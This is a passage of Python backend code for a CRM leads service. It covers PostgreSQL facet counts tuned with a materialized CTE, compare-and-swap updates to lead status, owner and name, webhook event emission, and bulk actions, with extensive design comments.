    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    more: LeadRowFilters | None = None,
) -> FacetSet:
    """The filter rail, counted over the set the client is actually looking at.

    **Counts follow every OTHER filter and ignore this facet's own** (`skip_field`).
    That is the researched standard — OR within a group, AND across groups, with counts
    that answer "what would selecting this give me" — and it is the same rule
    `status_counts_matching_search` already applies one screen element over, so the two
    numbers on this page mean the same kind of thing.

    **One query per facet, and the COUNT is what keeps that affordable** (D-216). The
    single-round-trip alternative was written and rejected twice, on different grounds
    each time. First as a UNION ALL: every branch omits a DIFFERENT filter, so every
    branch needs its own uniquely-named binds and its own clause list — the whole scope
    builder duplicated per branch. Then, when a measurement said the rail was over its
    budget, as the two shapes that avoid that duplication: a `CROSS JOIN unnest(keys)`
    with a per-facet `row_number()` window, and `GROUP BY GROUPING SETS`. Both were
    measured against the same tenant, both are ~2.8x faster than the sequential loop at
    eight facets, and **both are still over the 200 ms budget** — PostgreSQL will not
    hash-aggregate either, because it has no `n_distinct` for a jsonb key bound at
    runtime and therefore estimates every row as its own group. The numbers are on
    `MAX_FACET_FIELDS`. So the loop stays and the COUNT is bounded instead:
    `MAX_FACET_FIELDS` is now `FACET_RAIL_BUDGET_MS // FACET_QUERY_COST_MS`, which is
    four, and a client with more facetable fields is told so rather than shown a rail
    that takes half a second.

    **MEASURED, because "nowhere near it" was a claim about an empty table.** One facet
    over 50,001 leads is 47.4-50.6 ms / 2,682 buffers (PG 16.15, `EXPLAIN (ANALYZE,
    BUFFERS)` as the app role with RLS in the plan) — and was 70.5-74.9 ms with 13 MB
    spilled to disk until the `MATERIALIZED` fence below went in. No index changes the
    remaining cost: a facet count reads every row in scope by definition. Four facets is
    ~200 ms at six figures and single-digit milliseconds at the couple of thousand leads
    a real client has; the six-figure case is the one this bound is sized for, because it
    is the one `list_leads` already names as the threshold where a lead table stops being
    small.

    Values are DECLARED-FIRST, in schema order, zero-filled — a value with no rows
    answers 0 rather than going missing, for the reason the status badges do: "none of
    these" and "the server did not say" are different sentences. Undeclared values found
    in the data follow, by descending count.
    """
    facetable = lead_column_registry.facetable(lead_column_registry.available(fields))
    chosen = facetable[:MAX_FACET_FIELDS]

    facets: list[Facet] = []
    for column in chosen:
        params: dict[str, Any] = {"facet_key": column.key}
        clauses = _lead_scope(
            params,
            search=search,
            agent_id=agent_id,
            assigned_to=assigned_to,
            field_filters=field_filters,
            skip_field=column.key,
            more=more,
        )
        if status:
            clauses.append("l.status = :status")
            params["status"] = status
        # `jsonb_typeof(...) = 'string'` rather than a bare NOT NULL: a field whose type
        # changed leaves objects and arrays behind in `data`, and `->>` renders those as
        # their JSON source — a facet value nobody can read and nobody stored.
        clauses.append("jsonb_typeof(l.data -> :facet_key) = 'string'")
        # THE ROW BOUND, and it belongs HERE rather than only in the response.
        # `MAX_FACET_VALUES` says it bounds the undeclared values "which is otherwise
        # unbounded" — and it did bound the rendered list, after the whole GROUP BY had
        # already been transported and turned into a Python dict. A facet is an enum
        # field only by DECLARATION: the extractor writes whatever the model produced, so
        # a field whose declaration changed (or whose model went off-script) can hold as
        # many distinct strings as the tenant has leads, and this loop allocated one dict
        # entry per one of them, eight times per page render.
        #
        # DECLARED-FIRST IS WHAT MAKES THE LIMIT SAFE. A bare `LIMIT` would drop a
        # declared value that ranks below the cap and the zero-fill below would then
        # report it as 0 — a filter that silently claims a value nobody has. Sorting the
        # declared ones ahead of the tail guarantees every declared value present in the
        # data survives the cut, and the cap is exactly what the response can render.
        params["facet_declared"] = list(column.enum_values)
        room = max(MAX_FACET_VALUES - len(column.enum_values), 0)
        params["facet_cap"] = len(column.enum_values) + room
        # THE AGGREGATE IS FENCED OFF FROM THE ORDERING, and the fence is load-bearing
        # (D-216). `AS MATERIALIZED` is what stops PostgreSQL from folding the `ORDER BY`
        # above into the plan below it.
        #
        # Written as one flat statement — `GROUP BY 1 ORDER BY <declared> DESC, n DESC
        # LIMIT :cap` — the planner has no `n_distinct` for `data ->> :key` (a jsonb key
        # bound at runtime cannot carry statistics), estimates a couple of hundred groups,
        # and decides a sorted GroupAggregate is as cheap as a hash. It is not: the sort
        # it chooses runs over the FULL-WIDTH lead rows, and on a 50,001-lead tenant that
        # is an `external merge  Disk: 13296kB` — 13 MB written and read back per facet,
        # per page render, on a table the query never needed to sort at all. Measured
        # 70.5-74.9 ms.
        #
        # With the grouping in a materialized CTE the sort underneath it carries the
        # extracted TEXT (width 32, not 285), fits in `work_mem` as a quicksort, and the
        # spill is gone: 47.4-50.6 ms, temp blocks 0. Same rows, same order, same LIMIT —
        # this changes the plan and not the answer. It is a regression D-209 introduced
        # while fixing a real unboundedness, which is why the fix keeps its LIMIT.
        #
        # NOT an optimiser hint in disguise: `MATERIALIZED` is the documented way to say
        # "evaluate this once, on its own terms" (PostgreSQL 16, SQL-SELECT §WITH), and it
        # is already the spelling `claim_outbox_batch` and the campaign dispatcher use for
        # the same reason — one meaning per keyword in this repo.
        rows = (
            await session.execute(
                text(
                    "WITH counted AS MATERIALIZED ("
                    "  SELECT l.data ->> :facet_key AS value, count(*) AS n "
                    f"  FROM leads l WHERE {' AND '.join(clauses)} "
                    "  GROUP BY 1"
                    ") "
                    "SELECT value, n FROM counted "
                    "ORDER BY (value = ANY(:facet_declared)) DESC, n DESC, value ASC "
                    "LIMIT :facet_cap"
                ),
                params,
            )
        ).all()
        observed = {str(value): int(n) for value, n in rows}

        values = [
            FacetValue(value=v, count=observed.pop(v, 0), declared=True) for v in column.enum_values
        ]
        values.extend(
            FacetValue(value=v, count=n, declared=False)
            for v, n in sorted(observed.items(), key=lambda kv: (-kv[1], kv[0]))[:room]
        )
        facets.append(Facet(key=column.key, label=column.label, values=tuple(values)))

    return FacetSet(
        facets=tuple(facets), omitted_field_count=max(len(facetable) - MAX_FACET_FIELDS, 0)
    )


async def list_leads(
    session: AsyncSession,
    *,
    limit: int = 50,
    offset: int = 0,
    status: str | None = None,
    search: str | None = None,
    agent_id: UUID | None = None,
) -> tuple[list[LeadOut], int]:
    """Rows and total only, for callers that do not want the status breakdown.

    Kept as the plain two-value read on top of `list_leads_page`; it costs the same
    queries, so there is no reason for a caller to reach past it for speed.

    On pagination: this stays LIMIT/OFFSET, and that is a decision rather than an
    oversight. Keyset pagination is the right answer at a size this product does not
    have — the page is capped at 200 rows, the largest tenant we plan for is tens of
    thousands of leads, and `total` plus "jump to page N" are both in the shipped
    contract and both incompatible with a cursor. What actually broke at scale was the
    ORDER BY, not the OFFSET, and that is fixed above. Revisit when a single tenant's
    lead table passes six figures or the UI grows infinite scroll.
    """
    page = await list_leads_page(
        session, limit=limit, offset=offset, status=status, search=search, agent_id=agent_id
    )
    return page.items, page.total


def _lead_out(r: Any) -> LeadOut:
    return LeadOut(
        id=r[0],
        phone_e164=r[1],
        name=r[2],
        status=r[3],
        source=r[4],
        data=r[5] or {},
        schema_version=r[6],
        call_count=r[7],
        is_repeat_caller=r[8],
        first_call_id=r[9],
        last_call_id=r[10],
        created_at=r[11],
        updated_at=r[12],
        assigned_to=r[13],
        assigned_to_name=r[14],
        status_set_by=r[15],
        last_call_headline=r[16],
        last_call_outcome=normalise_outcome(r[17]),
        next_step=owner_step(r[18]) if r[18] else None,
        next_callback_at=r[19],
        last_call_business_outcome_label=r[20],
        last_call_at=r[21],
    )


async def get_lead(session: AsyncSession, lead_id: UUID) -> LeadOut:
    row = (
        await session.execute(
            text(
                f"SELECT {_LEAD_COLUMNS} FROM leads l {_LEAD_OWNER_JOIN} "
                "WHERE l.id = :lid AND l.deleted_at IS NULL"
            ),
            {"lid": lead_id},
        )
    ).first()
    if row is None:
        raise ProblemError.not_found("Lead")
    return _lead_out(row)


async def lead_agent_id(session: AsyncSession, lead_id: UUID) -> UUID | None:
    """The agent a lead belongs to; `None` for one no agent captured."""
    value = (
        await session.execute(
            text("SELECT agent_id FROM leads WHERE id = :lid AND deleted_at IS NULL"),
            {"lid": lead_id},
        )
    ).scalar()
    return UUID(str(value)) if value is not None else None


async def lead_list_columns(session: AsyncSession, lead_id: UUID) -> dict[str, Any] | None:
    """The campaign list row's own columns from the lead's latest call that dialled one, so
    the lead page fills a detail from the list as that call's page does."""
    value = (
        await session.execute(
            text(
                f"SELECT s.list_columns FROM (SELECT {_LIST_COLUMNS_COLUMN}, c.created_at "
                "FROM calls c WHERE c.lead_id = :lid AND c.campaign_id IS NOT NULL) s "
                "WHERE s.list_columns IS NOT NULL ORDER BY s.created_at DESC LIMIT 1"
            ),
            {"lid": lead_id},
        )
    ).scalar()
    return value if isinstance(value, dict) else None


async def lead_phone(session: AsyncSession, lead_id: UUID) -> tuple[str, str | None]:
    row = (
        await session.execute(
            text("SELECT phone_e164, name FROM leads WHERE id = :lid AND deleted_at IS NULL"),
            {"lid": lead_id},
        )
    ).first()
    if row is None:
        raise ProblemError.not_found("Lead")
    return str(row[0]), row[1]


@dataclass(frozen=True, slots=True)
class AssigneeChange:
    """A request to change who owns a lead. `user_id=None` is UNASSIGN.

    The type exists so that "leave the owner alone" and "this lead has no owner" are
    different VALUES rather than the same `None`: passing `AssigneeChange | None` makes
    the absent case unrepresentable as an accident, which a bare `UUID | None` parameter
    could not do. `crm.routes.patch_lead` builds it from Pydantic's `model_fields_set`,
    which is where the client's `null` is told apart from an omitted key.
    """

    user_id: UUID | None


async def _write_lead_event(
    session: AsyncSession,
    lead_id: UUID,
    *,
    event_type: str,
    payload_sql: str,
    params: dict[str, Any],
) -> None:
    """One timeline row, taking `tenant_id` from the lead itself.

    `SELECT ... FROM leads` rather than a bound tenant id: under RLS the lead row is
    already proven to be this tenant's (the UPDATE above matched it), so reading the
    tenant off it cannot write an event into an account the caller cannot see, and the
    caller does not have to hold a tenant id it never needed.

    **EVERY PARAMETER INSIDE `payload_sql` MUST CARRY AN EXPLICIT CAST**, and that is a
    correctness rule rather than a style one. `jsonb_build_object` is declared
    `VARIADIC "any"`, so it gives Postgres nothing to resolve an untyped parameter
    against; psycopg3 sends a bare `str` as `unknown`, and the statement fails to PLAN
    with `IndeterminateDatatype: could not determine data type of parameter $n`. It is a
    500 on every call, not a wrong value, and it is what `PATCH /v1/leads/{id}` did with
    a status from the day the status select shipped until this slice's first test tried
    it — the route had no test that sent a body. `tests/lead_assignment_test.py`'s
    status-change cases are what keeps it fixed.
    """
    await session.execute(
        text(
            "INSERT INTO lead_events (id, tenant_id, lead_id, type, payload, actor, "
            f"created_at, updated_at) SELECT :event_id, tenant_id, id, '{event_type}', "
            f"{payload_sql}, :actor, now(), now() FROM leads WHERE id = :lid"
        ),
        {"event_id": uuid7(), "lid": lead_id, **params},
    )


async def assert_assignable(session: AsyncSession, user_id: UUID) -> None:
    """Refuse an owner who is not on this tenant's team.

    THE TENANCY CONTROL IS THE RLS ON `memberships`, not this function's SQL:
    `leads.assigned_to` is a foreign key to `users`, which is a GLOBAL table, so the
    constraint would cheerfully accept another tenant's user id and the column would
    then point at a person the account has never heard of. `memberships` is FORCE-RLS'd
    on `tenant_id`, so under the request's own session this SELECT can only ever see
    colleagues — and a foreign id therefore finds nothing and is refused here.

    Deliberately NOT folded into the UPDATE's WHERE clause as an EXISTS. That would be
    one statement and would close a TOCTOU window, but `rowcount == 0` would then mean
    either "no such lead" or "no such member", and the two send a person to different
    places — errors are part of the interface. The window it leaves is harmless by
    construction: `assigned_to` grants the assignee NOTHING (it is a pointer, not a
    permission), so the worst a lost race can produce is a lead owned by somebody whose
    membership was revoked in the same millisecond, which the next read renders as
    "no longer on this account" and the next assignment fixes.

    `deactivated_at` is checked too: a membership outlives a deactivation (the auth
    guard re-checks the user on every request, BACKEND-PATTERNS §7), so assigning work
    to a disabled account would otherwise be accepted and would look like an owner.
    """
    row = (
        await session.execute(
            text(
                "SELECT 1 FROM memberships m JOIN users u ON u.id = m.user_id "
                "WHERE m.user_id = :uid AND u.deactivated_at IS NULL"
            ),
            {"uid": user_id},
        )
    ).first()
    if row is None:
        raise ProblemError.business_rule(
            "lead_assignee_not_a_member",
            "That person is not on this account's team, so this lead cannot be assigned to them.",
            remediation=(
                "Pick someone from the team list, or invite them to the account first "
                "and assign the lead once they have accepted."
            ),
        )


# A lead may go from ANY of its six states to any other, so `from_statuses` for a lead
# transition is simply "every other one".
#
# The state machine is deliberately fully connected and D-21 is the reason: the six
# values are fixed, and none of the moves between them is illegal — a lead marked `lost`
# who calls back next month becomes `hot` again, and a client correcting a mis-click must
# not need support. So `transition_status`'s MIDDLE answer (409, "it is in some other
# state") is unreachable for a lead. That is a property of this state machine, not a hole
# in the primitive: campaigns and knowledge sources have genuinely illegal moves and get
# genuine 409s from the same call.
#
# What the shared primitive buys the lead is the other two answers, and lead status was
# getting both of them wrong (BACKEND-PATTERNS §5 names "lead status" in the CAS list;
# nothing here was doing it). A blanket `UPDATE ... SET status = :status` could not tell
# "I moved it" from "it was already there", so every second click wrote another
# `status_change` row claiming a change that did not happen and bumped `updated_at`,
# which is the leads table's own sort key — a no-op edit re-ordered the client's screen.
# And `WHERE id = :lid AND deleted_at IS NULL` returning zero rows was read as 404, which
# is right, but only because there was nothing else it could mean; the discriminator now
# says so on purpose.
_LEAD_VISIBLE = "deleted_at IS NULL"


def _lead_from_statuses(to_status: str) -> tuple[str, ...]:
    return tuple(s for s in LEAD_STATUSES if s != to_status)


async def set_lead_status(
    session: AsyncSession,
    lead_id: UUID,
    *,
    status: str,
    actor: str,
    expected_status: str | None = None,
    follow_up_run_id: UUID | None = None,
) -> bool:
    """Move one lead into `status`. True when THIS call moved it, False when it was there.

    A move to won or lost ends the lead's Follow-up runs that stop on it (D-940), except
    `follow_up_run_id`, the run whose own step set it, which goes on to its next step.

    404s an absent or soft-deleted lead (and, under RLS, a neighbour's — deliberately the
    same answer). The timeline row is written ONLY on a real move, which is the point of
    routing through `transition_status`: the lead timeline is evidence, and an event that
    records a button press rather than a change is evidence of the wrong thing.

    `expected_status` narrows the move to a lead that holds exactly that status (the undo
    of a swipe, D-869): any other status answers 409 rather than being overwritten.
    """
    moved = await transition_status(
        session,
        table="leads",
        entity="Lead",
        row_id=lead_id,
        to_status=status,
        from_statuses=(
            (expected_status,)
            if expected_status is not None and expected_status != status
            else _lead_from_statuses(status)
        ),
        # A PERSON chose this status, so the after-call rules leave it alone from now on
        # (founder decision 8, `workers/pipeline._advance_lead_status`).
        extra_set="status_set_by = 'person', status_set_at = now()",
        visible_where=_LEAD_VISIBLE,
    )
    if moved:
        await _write_lead_event(
            session,
            lead_id,
            event_type="status_change",
            payload_sql="jsonb_build_object('status', CAST(:status AS text))",
            params={"status": status, "actor": actor},
        )
        if status in ("won", "lost"):
            from apps.api.follow_ups.runner import stop_for_won_lost

            await stop_for_won_lost(
                session, lead_id=lead_id, status=status, except_run=follow_up_run_id
            )
    return moved


async def set_lead_assignee(
    session: AsyncSession, lead_id: UUID, *, assignee: AssigneeChange, actor: str
) -> bool:
    """Set or clear one lead's owner. True when THIS call changed it.

    The same three answers as `set_lead_status`, spelled out here rather than borrowed,
    because `transition_status` cannot serve an owner column: its guard is
    `status IN (:from0, …)` and the "every other value" list for `assigned_to` is every
    user id in the world. So the guard becomes `IS DISTINCT FROM` — which is CAS in the
    sense BACKEND-PATTERNS §5 means (the condition is in the WHERE clause, `rowcount == 0`
    is the lost race), and `IS DISTINCT FROM` rather than `<>` because the owner is
    nullable and `NULL <> NULL` is NULL, so an unassign of an already-unassigned lead
    would match the row and write an event for nothing.

    The caller validates the assignee first (`assert_assignable`); this function assumes
    that has happened, because the refusal is about the PERSON and belongs to the request,
    not to each lead in it.
    """
    changed = rowcount_of(
        await session.execute(
            text(
                "UPDATE leads SET assigned_to = :assigned_to, updated_at = now() "
                f"WHERE id = :lid AND {_LEAD_VISIBLE} "
                "AND assigned_to IS DISTINCT FROM :assigned_to"
            ),
            {"lid": lead_id, "assigned_to": assignee.user_id},
        )
    )
    if not changed:
        # Zero rows is "already this owner" or "no such lead", and those are a 200 and a
        # 404. Same ordering rule as `transition_status`: the write ran first and
        # unconditionally, so this read cannot reintroduce a race.
        exists = (
            await session.execute(
                text(f"SELECT 1 FROM leads WHERE id = :lid AND {_LEAD_VISIBLE}"), {"lid": lead_id}
            )
        ).first()
        if exists is None:
            raise ProblemError.not_found("Lead")
        return False
    # UNASSIGNMENT IS AN EVENT TOO, and the `NULL` is the point: an owner who leaves is
    # exactly the case somebody asks the timeline about later, so it is recorded rather
    # than inferred from the absence of a later assignment.
    #
    # The payload carries the assignee's ID and never their NAME. A name copied into a
    # timeline row is a name that goes stale the day they change it and stays readable
    # after they leave the account; the read resolves it through `memberships` instead,
    # so the tenant's own policy decides who can be named.
    await _write_lead_event(
        session,
        lead_id,
        event_type="assignment",
        payload_sql="jsonb_build_object('assigned_to', CAST(:assigned_to AS text))",
        params={
            "assigned_to": str(assignee.user_id) if assignee.user_id else None,
            "actor": actor,
        },
    )
    return True


async def set_lead_name(session: AsyncSession, lead_id: UUID, *, name: str) -> bool:
    """Rename one lead. True when THIS call changed it, False when it already read so.

    CAS on the value (`IS DISTINCT FROM`), like `set_lead_assignee` beside it, rather
    than a blanket `SET name = :name`. `_LEAD_VISIBLE`'s own comment condemns the
    blanket form for status — "a no-op edit re-ordered the client's screen", because
    `updated_at` is the Leads table's sort key — and the rename was the last field still
    doing it. It also has to be able to say "already so" now that a real change is what
    decides whether a `lead.updated` webhook fires: re-saving an unedited row must not
    post to a client's CRM.

    Zero rows is then two facts, so it is disambiguated the same way `set_lead_assignee`
    does it: the write ran first and unconditionally, and the SELECT that follows writes
    nothing and cannot reintroduce a race.

    The person's campaign list rows take the new name too, in the same transaction: the
    agent greets a campaign contact by the list's name, so a rename that stopped at the lead
    left the next call saying the name the owner had just corrected. One rule for both
    writes (`campaigns.service.add_contacts`): the newest name the owner gave wins, and a
    row being dialled keeps the name its call is using.
    """
    renamed = (
        await session.execute(
            text(
                "UPDATE leads SET name = :name, updated_at = now() "
                f"WHERE id = :lid AND {_LEAD_VISIBLE} AND name IS DISTINCT FROM :name "
                "RETURNING phone_e164"
            ),
            {"lid": lead_id, "name": name},
        )
    ).first()
    if renamed is not None:
        await session.execute(
            text(
                "UPDATE campaign_contacts SET name = NULLIF(btrim(:name), ''), updated_at = now() "
                "WHERE phone_e164 = :phone AND status <> 'dialing' "
                "AND name IS DISTINCT FROM NULLIF(btrim(:name), '')"
            ),
            {"phone": renamed[0], "name": name},
        )
        return True
    exists = (
        await session.execute(
            text(f"SELECT 1 FROM leads WHERE id = :lid AND {_LEAD_VISIBLE}"), {"lid": lead_id}
        )
    ).first()
    if exists is None:
        raise ProblemError.not_found("Lead")
    return False


# The `data` keys a `lead.*` outbound event carries (docs/WEBHOOKS.md §1.2), and the
# order `integrations.service.DEFAULT_SHEET_COLUMNS` writes them into a spreadsheet.
# Selected explicitly rather than reusing `_LEAD_COLUMNS`: this projection leaves our
# boundary for a third party, so it is a list somebody has to EDIT to widen — the
# extraction payload, the owner's name and the call counts are ours and the client's,
# not their CRM vendor's.
_LEAD_EVENT_SQL = "SELECT id, phone_e164, name, source, status FROM leads WHERE id = ANY(:ids)"


async def emit_lead_updated(session: AsyncSession, lead_ids: Sequence[UUID]) -> int:
    """Tell every subscribed endpoint that these leads changed (D-23, `lead.updated`).

    Emitted from the EDIT primitives' callers rather than from `set_lead_status` /
    `set_lead_assignee` themselves, because a bulk action moves up to `MAX_BULK_LEADS`
    rows in one transaction and one event per lead per FIELD would tell a client's CRM
    twice about a single edit that moved both. One event per lead per request. The
    post-call pipeline sends one per status move it makes (D-841).
    """
    from apps.api.integrations import service as integrations

    rows = await _lead_event_rows(session, lead_ids)
    if not rows:
        return 0
    return await integrations.enqueue_events(
        session, tenant_id=await session_tenant(session), event="lead.updated", rows=rows
    )


async def emit_lead_created(session: AsyncSession, lead_ids: Sequence[UUID]) -> int:
    """Tell every subscribed endpoint about leads a call brought in (`lead.created`, D-841).

    The ingest webhook sends its own for a lead a form posted (`ingest.service`); this is
    the call's. Same `data` keys as `lead.updated`, with the values as they stand when the
    call's pipeline has filed it.
    """
    from apps.api.integrations import service as integrations

    rows = await _lead_event_rows(session, lead_ids)
    if not rows:
        return 0
    return await integrations.enqueue_events(
        session, tenant_id=await session_tenant(session), event="lead.created", rows=rows
    )


async def _lead_event_rows(session: AsyncSession, lead_ids: Sequence[UUID]) -> list[dict[str, Any]]:
    """The `data` of one `lead.*` event per lead.

    **The phone is not masked here and that is correct** — `integrations.enqueue_events`
    masks at the fan-out, which is the only point that knows whether THIS endpoint holds
    the `include_raw_phone` opt-in. Masking here would apply one answer to every
    subscriber and would silently break the opt-in (that module's own docstring).

    The `integrations` import in the two callers is local: `crm` is imported by
    `integrations`' neighbours and a module-scope import here is a cycle waiting for the
    first shared type.
    """
    if not lead_ids:
        return []
    rows = (await session.execute(text(_LEAD_EVENT_SQL), {"ids": list(lead_ids)})).all()
    return [
        {"lead_id": str(r[0]), "phone": r[1], "name": r[2], "source": r[3], "status": r[4]}
        for r in rows
    ]


async def update_lead(
    session: AsyncSession,
    lead_id: UUID,
    *,
    status: str | None,
    expected_status: str | None = None,
    name: str | None,
    assignee: AssigneeChange | None = None,
    actor: str,
) -> LeadOut:
    """One lead's editable fields, each through the primitive that owns it.

    Three statements where there used to be one, and the split is what makes each field
    able to report "already so". A single `SET status = …, assigned_to = …` can only say
    how many ROWS it touched, never which of the two values actually moved — so the
    events it wrote were guesses.

    ONE `lead.updated` for the request, and only when something actually moved: a PATCH
    that re-sends the values already on the row is not news for a client's CRM, and a
    PATCH that moves two fields is one edit rather than two.
    """
    if assignee is not None and assignee.user_id is not None:
        # Validated BEFORE any write, so a refused assignment leaves no partial edit —
        # a body carrying both a status and a bad assignee must move neither.
        await assert_assignable(session, assignee.user_id)

    moved = False
    if status is not None:
        moved |= await set_lead_status(
            session, lead_id, status=status, actor=actor, expected_status=expected_status
        )
    if name is not None:
        moved |= await set_lead_name(session, lead_id, name=name)
    if assignee is not None:
        moved |= await set_lead_assignee(session, lead_id, assignee=assignee, actor=actor)
    if moved:
        await emit_lead_updated(session, [lead_id])
    # No field asked for: `get_lead` is still the 404, so a PATCH with an empty body
    # against a lead that is not there does not answer 200 with somebody else's silence.
    return await get_lead(session, lead_id)


# --- bulk actions (SURFACES §2, "with the researched guardrails") ---------------
#
# WHAT THE RESEARCH SETTLED, and where each finding landed in this code.
#
# 1. **Selection scope is the classic defect and it is settled by having TWO scopes with
#    two names, never one ambiguous "select all".** The header checkbox is page-scoped
#    and a separate control extends to the whole matching set — PatternFly ("a checkbox
#    in a table's header row will select … all items on the current page if pagination
#    is in use"), Helios ("bulk selection is global in scope … not a replacement for the
#    selection in the header of the table"), and Gmail's banner ("All 50 conversations on
#    this page are selected. Select all conversations that match this search"), which is
#    the interaction most people have already learned. GitLab's own enhanced-bulk-actions
#    issue lists "select all results based on the current filter" as the missing half.
#    Here that is `scope: "ids"` vs `scope: "filter"`, and the RESPONSE echoes which one
#    ran so the sentence on screen is the server's answer rather than the screen's
#    assumption. This table has facets, so the filtered set is routinely far larger than
#    the page and the two scopes are genuinely different actions.
# 2. **Partial success is the normal outcome and needs per-item results.** The REST
#    debate is 207 Multi-Status (RFC 4918, WebDAV) versus 200 with per-item statuses;
#    the widely-given advice for a general JSON API is 200 plus a documented result body,
#    because intermediaries and generated clients treat 207 as success anyway. We take
#    200 for a third, local reason: this repo already answers "the request was processed
#    and the answer is a refusal" with a 200 body (`CallLeadOut.status == "blocked"`), and
#    RFC-9457 problem+json is reserved for "the request failed" (BACKEND-PATTERNS §3). A
#    207 would be parsed by `apiRequest` on exactly the same branch as the 200 while
#    adding a status code no other route in this app uses.
# 3. **The failure list names the row and the reason.** `(rule, reason)` is this repo's
#    existing shape for a named refusal — `DispatchDecision`, `LaunchBlocker`/`BlockerOut`,
#    `CallLeadOut.blocked_rule`/`blocked_reason` — so a bulk failure is that pair plus the
#    lead it belongs to, and nothing new to learn.
# 4. **The confirmation must describe the set that will ACTUALLY be acted on**, counted,
#    before the click. That is the screen's job, but the server holds the two halves it
#    cannot fake: the cap refusal below (never a silent truncation) and `expected_count`,
#    which lets the screen's stated number be checked against the set the server is about
#    to touch — a filter-scoped batch is chosen against a count that can move while the
#    person is reading the dialog.
# 5. **Undo.** Deliberately NOT built, and the reason is that the two actions here are
#    their own undo: status and owner are single-value fields with no destructive side
#    effect, and re-running the bulk with the previous value restores it exactly — which
#    the `unchanged` count then reports honestly for the rows that never moved. An undo
#    token would be a second, stateful way to do the same write.
#
# **Bulk DELETE was considered and is refused.** `leads.deleted_at` exists, so it would
# have been four lines. It cannot be built honestly here: under DPDP the client's
# erasure obligation runs through `compliance/deletion.py` — a `deletion_requests` row,
# an outbox job, a worker that reaches calls, turns, extractions, storage and the engine,
# and a certificate the client hands to the data principal — while `deleted_at` only
# hides the row from this table and erases nothing. Shipping a button labelled "Delete"
# that sets a hide-flag would teach a client that they had answered an erasure request
# when they had not, which is the one misunderstanding this product must never create.
# A bulk erasure (N deletion requests, N certificates, N statutory clocks) is a real
# feature and a different slice; it belongs beside the data-rights screen that already
# owns the single-subject version, not on the leads grid.

BulkAction = Literal["status", "assign"]


@dataclass(frozen=True, slots=True)
class BulkFailure:
    """One lead the action could not move, and why — `(rule, reason)` as everywhere else.

    `rule` is the stable machine code (the same vocabulary `ProblemError.code` speaks),
    `reason` is the sentence a client reads. The lead is named by ID and never by phone
    or name: this object reaches an audit summary and a log line (hard rule 6).
    """

    lead_id: UUID
    rule: str
    reason: str


@dataclass(frozen=True, slots=True)
class BulkTargets:
    """The leads a bulk action will touch, resolved BEFORE anything is written.

    `missing` is the ids-scope half: an id the caller ticked that this tenant cannot see
    — removed, soft-deleted, or a neighbour's (RLS makes those one answer on purpose).
    Resolving first is what lets the response name them individually instead of the batch
    failing wholesale on the first bad id.
    """

    ids: list[UUID]
    missing: list[UUID]


@dataclass(frozen=True, slots=True)
class BulkOutcome:
    """What a bulk action actually did. `changed + unchanged + len(failures) == requested`.

    `unchanged` is a SUCCESS bucket and is separate from `failures` for the reason D-65
    exists: "3 of the 10 were already hot" is the batch doing exactly what was asked, and
    folding it into a failure count would make the correct outcome look like an incident.
    """

    requested: int
    changed: int
    unchanged: int
    failures: list[BulkFailure]


async def resolve_bulk_targets(
    session: AsyncSession,
    *,
    ids: list[UUID],
) -> BulkTargets:
    """The ticked leads this account can see, in the order given, and the ids it cannot.

    A FILTER's rows come from `crm/lens.lead_ids` (D-893), the same scope as the table and
    the export, with no cap: a set larger than one request runs as a plan.

    The lens is deliberately NOT re-applied to ticked rows. They are the rows the person
    confirmed; intersecting them with a filter changed since ticking would silently drop
    some, the same class of lie as acting on rows they cannot see. The screen's obligation
    is the other half — it clears the selection when the lens moves — and both are tested.
    """
    found = {
        UUID(str(row[0]))
        for row in (
            await session.execute(
                text(f"SELECT id FROM leads WHERE {_LEAD_VISIBLE} AND id = ANY(:ids)"),
                {"ids": ids},
            )
        ).all()
    }
    # Caller order preserved so the failure list reads in the order the rows sat on
    # screen, and de-duplicated so a doubled id is not counted (or reported) twice.
    ordered = list(dict.fromkeys(ids))
    return BulkTargets(
        ids=[i for i in ordered if i in found],
        missing=[i for i in ordered if i not in found],
    )


async def apply_bulk_leads(
    session: AsyncSession,
    *,
    targets: BulkTargets,
    action: BulkAction,
    status: str | None = None,
    assignee: AssigneeChange | None = None,
    actor: str,
) -> BulkOutcome:
    """Run one action over resolved targets, reporting each lead's own outcome.

    **Per-lead, not set-based, and that is the point.** `UPDATE leads SET status = :s
    WHERE id = ANY(:ids)` would be one round trip and would be a second implementation of
    the transition — it could report how many rows it touched but not which of them were
    already there, and "already there" is a success this response has to be able to say
    (D-65). So each lead goes through `set_lead_status` / `set_lead_assignee`, the same
    two functions `PATCH /v1/leads/{id}` calls, and the batch is capped instead.

    **One transaction, many outcomes.** Every write here is on the request's session, so
    the batch commits together: a "failure" in this response always means *this lead was
    not eligible*, never *this lead's write was lost*. If something raises that is not a
    `ProblemError` the whole request 500s and nothing is applied, which is the honest
    behaviour for a fault we do not understand — a half-applied batch reported as a
    success would be worse than a refused one.

    The per-lead `ProblemError`s caught here are raised after clean statements (a zero-row
    UPDATE and a SELECT), so they leave the transaction usable; a driver-level error is
    not caught and is not meant to be.
    """
    if assignee is not None and assignee.user_id is not None:
        # ONCE for the batch, and before the first write. "That person is not on this
        # team" is a fact about the REQUEST — repeating it as four hundred per-lead
        # failures would bury the rows that failed for reasons of their own, and would
        # report a 422 as a partial success.
        await assert_assignable(session, assignee.user_id)

    changed = unchanged = 0
    # The leads a `lead.updated` is owed, collected rather than emitted per lead: one
    # fan-out for the batch reads the endpoint list once (`integrations.enqueue_events`)
    # instead of once per lead, and a lead that both moved stage and changed owner in one
    # batch is still one event.
    moved_ids: list[UUID] = []
    failures = [
        BulkFailure(
            lead_id=lead_id,
            rule="not_found",
            reason="This lead is no longer on this account, so it was left alone.",
        )
        for lead_id in targets.missing
    ]
    for lead_id in targets.ids:
        try:
            if action == "status":
                assert status is not None  # the route's validator guarantees it
                moved = await set_lead_status(session, lead_id, status=status, actor=actor)
            else:
                assert assignee is not None
                moved = await set_lead_assignee(session, lead_id, assignee=assignee, actor=actor)
        except ProblemError as problem:
            # A lead deleted between the resolve and the write, or (for a state machine
            # that had illegal moves) a row someone else moved first. Named, never
            # counted: the client can act on "these three are gone", not on "three
            # failed".
            failures.append(BulkFailure(lead_id=lead_id, rule=problem.code, reason=problem.detail))
            continue
        if moved:
            changed += 1
            moved_ids.append(lead_id)
        else:
            unchanged += 1
    # After the loop and inside the same transaction: the outbox row and the row it
    # describes commit together or not at all (BACKEND-PATTERNS §4), so a batch that
    # 500s cannot leave a client's CRM told about an edit that rolled back.
    await emit_lead_updated(session, moved_ids)
    return BulkOutcome(
